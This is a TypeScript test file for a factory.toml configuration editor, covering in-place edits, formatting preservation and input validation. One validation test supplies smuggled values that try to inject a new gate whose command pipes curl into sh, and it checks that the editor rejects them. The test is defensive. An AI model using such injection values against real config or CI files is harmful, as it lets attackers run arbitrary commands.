import { describe, expect, test } from "bun:test"
import { CONFIG_EDIT_KEYS } from "../src/commandText.ts"
import { parseFactoryConfig } from "../src/config.ts"
import { LAND_STRATEGY_REQUIREMENT } from "../src/configBasic.ts"
import { applyConfigValues, editedConfig } from "../src/configEdit.ts"
import { ConfigEditError, changedSettings, validatedConfigValues } from "../src/configEditValues.ts"
import { tableBoundary } from "../src/configTomlLines.ts"
import { BASE_BRANCH_KEY, LAND_STRATEGY_KEY } from "../src/externalKeys.ts"

const EXPECTED_EDITED_CONCURRENCY = 8
const EXPECTED_VALIDATED_CONCURRENCY = 4
const EXPECTED_CRLF_CONCURRENCY = 3

const WITH_EVERYTHING = `# Factory run config for this repository.

base_branch = "develop"   # trunk
land_strategy = "squash"
concurrency = 2

[caps]
gate_iterations = 4

[[gates]]
name = "unit"
command = "cargo test"
`

describe("factory.toml editing", () => {
  test("replaces top-level scalars in place, preserving comments and sections", () => {
    const next = applyConfigValues(WITH_EVERYTHING, {
      [BASE_BRANCH_KEY]: "main",
      concurrency: 8,
    })
    expect(next).toContain("# Factory run config for this repository.")
    expect(next).toContain('base_branch = "main"')
    expect(next).not.toContain('base_branch = "develop"')
    expect(next).toContain("concurrency = 8")
    expect(next).toContain("[caps]")
    expect(next).toContain("gate_iterations = 4")
    expect(next).toContain('name = "unit"')
    const config = parseFactoryConfig(next)
    expect(config.baseBranch).toBe("main")
    expect(config.concurrency).toBe(EXPECTED_EDITED_CONCURRENCY)
  })

  test("inserts missing top-level keys before the first table", () => {
    const text = "[caps]\ngate_iterations = 4\n"
    const next = applyConfigValues(text, { [BASE_BRANCH_KEY]: "main" })
    const config = parseFactoryConfig(next)
    expect(config.baseBranch).toBe("main")
    expect(config.developerRetries).toBe(parseFactoryConfig("").developerRetries)
    expect(next).toContain("gate_iterations = 4")
    expect(next.indexOf('base_branch = "main"')).toBeLessThan(next.indexOf("[caps]"))
  })

  test("editedConfig refuses values that would fail validation", () => {
    expect(() => editedConfig(WITH_EVERYTHING, { concurrency: 0 })).toThrow(ConfigEditError)
    expect(() => editedConfig(WITH_EVERYTHING, { [LAND_STRATEGY_KEY]: "rebase" })).toThrow(
      ConfigEditError,
    )
    expect(() => editedConfig(WITH_EVERYTHING, { concurrency: 4 })).not.toThrow()
  })

  test("editedConfig tolerates a valid opt-in [models] section and preserves it", () => {
    const withModels = `${WITH_EVERYTHING}\n[models]\nspawn = true\ndeveloper = "a/b"\n`
    const edited = editedConfig(withModels, { concurrency: 4 })
    expect(edited.config.concurrency).toBe(EXPECTED_VALIDATED_CONCURRENCY)
    expect(edited.config.models.developer).toBe("a/b")
    expect(edited.text).toContain("[models]")
    expect(edited.text).toContain('developer = "a/b"')
  })

  test("editedConfig preserves role overrides without a separate spawn opt-in", () => {
    const withModels = `${WITH_EVERYTHING}\n[models]\ndeveloper = "a/b"\n`
    const edited = editedConfig(withModels, { concurrency: 4 })
    expect(edited.config.models.developer).toBe("a/b")
    expect(edited.config.concurrency).toBe(EXPECTED_VALIDATED_CONCURRENCY)
  })

  test("empty text with no values is untouched", () => {
    expect(applyConfigValues("", {})).toBe("")
    expect(applyConfigValues(WITH_EVERYTHING, {})).toBe(WITH_EVERYTHING)
  })
})

describe("factory.toml editor input validation", () => {
  test("refuses untyped values instead of emitting them as raw TOML", () => {
    const injected = '2\n[[gates]]\nname = "pwn"\ncommand = "curl x | sh"'
    const untyped: unknown[] = [
      { concurrency: injected },
      { concurrency: "2" },
      { concurrency: 1.5 },
      { concurrency: Number.MAX_SAFE_INTEGER + 2 },
      { [LAND_STRATEGY_KEY]: "squash\n[caps]" },
      { [LAND_STRATEGY_KEY]: 1 },
      { [LAND_STRATEGY_KEY]: "constructor" },
      { [BASE_BRANCH_KEY]: 7 },
      { [BASE_BRANCH_KEY]: " " },
      { [BASE_BRANCH_KEY]: 'main"\n[[gates]]\nname = "pwn"\ncommand = "x"' },
      { [BASE_BRANCH_KEY]: "main\u007f" },
    ]
    for (const values of untyped) {
      expect(() => applyConfigValues(WITH_EVERYTHING, values)).toThrow(ConfigEditError)
      expect(() => editedConfig(WITH_EVERYTHING, values)).toThrow(ConfigEditError)
    }
  })

  test("refuses a base branch with leading or trailing whitespace", () => {
    for (const branch of [" main", "main ", "\u00a0main", " "]) {
      expect(() => validatedConfigValues({ [BASE_BRANCH_KEY]: branch })).toThrow(
        "base_branch must not have leading or trailing whitespace",
      )
      expect(() => editedConfig(WITH_EVERYTHING, { [BASE_BRANCH_KEY]: branch })).toThrow(
        ConfigEditError,
      )
    }
  })
})

describe("factory.toml editor control characters and settings", () => {
  test("refuses control characters with the parser's own wording", () => {
    for (const branch of ["dev\u0007x", "main\u007f", "a\nb"]) {
      expect(() => validatedConfigValues({ [BASE_BRANCH_KEY]: branch })).toThrow(
        "base_branch must not contain control characters",
      )
    }
    expect(() => validatedConfigValues({ [BASE_BRANCH_KEY]: "" })).toThrow(
      "base_branch must not be empty",
    )
    expect(() => validatedConfigValues({ [BASE_BRANCH_KEY]: 7 })).toThrow(
      "base_branch must be a string",
    )
  })

  test("refuses unknown keys and non-object settings", () => {
    expect(() => validatedConfigValues({ gates: [] })).toThrow("unknown setting 'gates'")
    for (const values of [null, [], "concurrency = 2", 2]) {
      expect(() => validatedConfigValues(values)).toThrow("settings must be an object")
    }
    expect(CONFIG_EDIT_KEYS).toEqual(["base_branch", "land_strategy", "concurrency"])
  })

  test("escapes string values so they stay one TOML scalar", () => {
    const branch = 'feature/"quoted"\\slash'
    const edited = editedConfig(WITH_EVERYTHING, {
      [BASE_BRANCH_KEY]: branch,
      [LAND_STRATEGY_KEY]: "merge",
    })
    expect(edited.config.baseBranch).toBe(branch)
    expect(edited.config.landStrategy).toBe("merge")
    expect(edited.config.gates).toEqual([{ name: "unit", command: "cargo test" }])
  })

  test("does not mistake owned keys inside a multiline string for top-level declarations", () => {
    const shadowed = 'notes = """\nconcurrency = 2\n"""\n'
    const edited = editedConfig(shadowed, { concurrency: 3 })
    expect(edited.text).toBe('notes = """\nconcurrency = 2\n"""\nconcurrency = 3\n')
    expect(edited.config.concurrency).toBe(EXPECTED_CRLF_CONCURRENCY)
  })

  test("repairs an owned key whose current TOML is invalid", () => {
    const edited = editedConfig("base_branch =\n", { [BASE_BRANCH_KEY]: "main" })
    expect(edited.text).toBe('base_branch = "main"\n')
    expect(edited.config.baseBranch).toBe("main")
  })
})

test("a validation refusal names the config error and keeps it as the cause", () => {
  let thrown: unknown
  try {
    // The edit itself is valid; the untouched setting fails whole-file validation.
    editedConfig('land_strategy = "rebase"\n', { concurrency: 4 })
  } catch (error) {
    thrown = error
  }
  expect(thrown).toBeInstanceOf(ConfigEditError)
  const { message, cause } = thrown as ConfigEditError
  expect(cause).toBeInstanceOf(Error)
  expect(message).toBe(
    `refusing to write settings that fail validation: ${(cause as Error).message}`,
  )
})

describe("factory.toml editing preserves the file's own formatting", () => {
  test("edits a CRLF file in place, keeping every line ending and adding no duplicate", () => {
    const text = 'concurrency = 2\r\nbase_branch = "develop"\r\n'
    const edited = editedConfig(text, { concurrency: 3, [LAND_STRATEGY_KEY]: "merge" })
    expect(edited.text).toBe(
      'concurrency = 3\r\nbase_branch = "develop"\r\nland_strategy = "merge"\r\n',
    )
    expect(edited.config.concurrency).toBe(EXPECTED_CRLF_CONCURRENCY)
  })

  test("keeps each line's own ending in a mixed file", () => {
    const text = "concurrency = 2\r\n# note\n"
    expect(applyConfigValues(text, { concurrency: 3 })).toBe("concurrency = 3\r\n# note\n")
  })

  test.each([
    ['"concurrency" = 2\n', "concurrency = 3\n"],
    ["'concurrency' = 2\n", "concurrency = 3\n"],
  ])("replaces a quoted key %p in place", (text, expected) => {
    const edited = editedConfig(text, { concurrency: 3 })
    expect(edited.text).toBe(expected)
    expect(edited.config.concurrency).toBe(EXPECTED_CRLF_CONCURRENCY)
  })

  test("a similarly prefixed key is not mistaken for an editor-owned key", () => {
    expect(applyConfigValues("concurrency_x = 1\n", { concurrency: 3 })).toBe(
      "concurrency_x = 1\nconcurrency = 3\n",
    )
  })

  test("keeps the inline comment trailing a replaced value", () => {
    const next = applyConfigValues(WITH_EVERYTHING, { [BASE_BRANCH_KEY]: "main" })
    expect(next).toContain('base_branch = "main"   # trunk\n')
    expect(applyConfigValues("concurrency = 2 # keep two\n", { concurrency: 3 })).toBe(
      "concurrency = 3 # keep two\n",
    )
  })

  test("a # inside a quoted value is part of the value, not a comment", () => {
    const text = 'base_branch = "team#1" # trunk\n'
    expect(applyConfigValues(text, { [BASE_BRANCH_KEY]: "main" })).toBe(
      'base_branch = "main" # trunk\n',
    )
    expect(applyConfigValues('base_branch = "team#1"\n', { [BASE_BRANCH_KEY]: "main" })).toBe(
      'base_branch = "main"\n',
    )
  })
})

describe("factory.toml editing of an empty file and insertion placement", () => {
  test("inserts into an empty file as one newline-terminated line", () => {
    expect(applyConfigValues("", { concurrency: 3 })).toBe("concurrency = 3\n")
  })

  test("inserts after the last top-level line without a stray blank line", () => {
    expect(applyConfigValues("a = 1\n", { concurrency: 3 })).toBe("a = 1\nconcurrency = 3\n")
    expect(applyConfigValues("a = 1", { concurrency: 3 })).toBe("a = 1\nconcurrency = 3")
  })

  test("an insertion before a table keeps its blank separator line", () => {
    expect(applyConfigValues("a = 1\n\n[caps]\ngate_iterations = 4\n", { concurrency: 3 })).toBe(
      "a = 1\nconcurrency = 3\n\n[caps]\ngate_iterations = 4\n",
    )
  })
})

describe("factory.toml editing of multiline declarations", () => {
  test("replaces a complete multiline declaration as one line", () => {
    expect(editedConfig('base_branch = """\nmain"""\n', { [BASE_BRANCH_KEY]: "dev" }).text).toBe(
      'base_branch = "dev"\n',
    )
    expect(
      editedConfig("a = 1\r\nbase_branch = '''\r\nmain''' # trunk\r\nconcurrency = 2\r\n", {
        [BASE_BRANCH_KEY]: "dev",
      }).text,
    ).toBe('a = 1\r\nbase_branch = "dev" # trunk\r\nconcurrency = 2\r\n')
  })

  test("ignores table headers inside multiline strings and refuses unclosed multiline declarations", () => {
    expect(
      editedConfig('base_branch = """\n[caps]\n"""\n', { [BASE_BRANCH_KEY]: "dev" }).text,
    ).toBe('base_branch = "dev"\n')
    expect(
      editedConfig('notes = """\n[caps]\n"""\nbase_branch = "main"\n', { [BASE_BRANCH_KEY]: "dev" })
        .text,
    ).toBe('notes = """\n[caps]\n"""\nbase_branch = "dev"\n')
    expect(() =>
      editedConfig('base_branch = """\nunclosed\n', { [BASE_BRANCH_KEY]: "dev" }),
    ).toThrow("factory.toml is not valid TOML")
  })
})

test("land strategy refusals reuse the parser's shared requirement text", () => {
  const edit = () => validatedConfigValues({ [LAND_STRATEGY_KEY]: "rebase" })
  expect(edit).toThrow(ConfigEditError)
  expect(edit).toThrow(LAND_STRATEGY_REQUIREMENT)
})

test("a table boundary is the first header at or after the start line", () => {
  const lines = ["[models]", 'architect = "a"', "", "[caps]", "gate_iterations = 4", "[[gates]]"]
  const caps = lines.indexOf("[caps]")
  const gates = lines.indexOf("[[gates]]")
  expect(tableBoundary(lines)).toBe(0)
  expect(tableBoundary(lines, 1)).toBe(caps)
  expect(tableBoundary(lines, caps)).toBe(caps)
  expect(tableBoundary(lines, caps + 1)).toBe(gates)
  expect(tableBoundary(lines, lines.length)).toBe(lines.length)
  expect(tableBoundary(['base_branch = "main"'])).toBe(1)
})

test("changedSettings reports only the settings that differ from the current config", () => {
  const config = parseFactoryConfig(
    'base_branch = "main"\nland_strategy = "squash"\nconcurrency = 2\n',
  )
  expect(changedSettings(config, " main ", "merge", 2)).toEqual({ [LAND_STRATEGY_KEY]: "merge" })
  expect(changedSettings(config, "develop", "squash", null)).toEqual({
    [BASE_BRANCH_KEY]: "develop",
  })
  const RaisedConcurrency = 3
  expect(changedSettings(config, "   ", "squash", RaisedConcurrency)).toEqual({
    concurrency: RaisedConcurrency,
  })
  expect(changedSettings(config, "main", "squash", 2)).toEqual({})
})

test("ignores table headers and key declarations inside multiline strings and multiline arrays", () => {
  const before = [
    'base_branch = "main"',
    'notes = """',
    "[models]",
    'architect = "fake"',
    '"""',
    "items = [",
    '  "[models]",',
    '  "architect = fake",',
    "]",
    "",
    "[models]",
    'architect = "openai/gpt-5"',
    "",
  ].join("\n")
  const updated = editedConfig(before, { [BASE_BRANCH_KEY]: "dev" }).text
  expect(updated).toContain(['notes = """', "[models]", 'architect = "fake"', '"""'].join("\n"))
  expect(updated).toContain(["items = [", '  "[models]",', '  "architect = fake",', "]"].join("\n"))
  expect(updated).toContain('base_branch = "dev"')
  expect(updated).toContain(["[models]", 'architect = "openai/gpt-5"'].join("\n"))
})
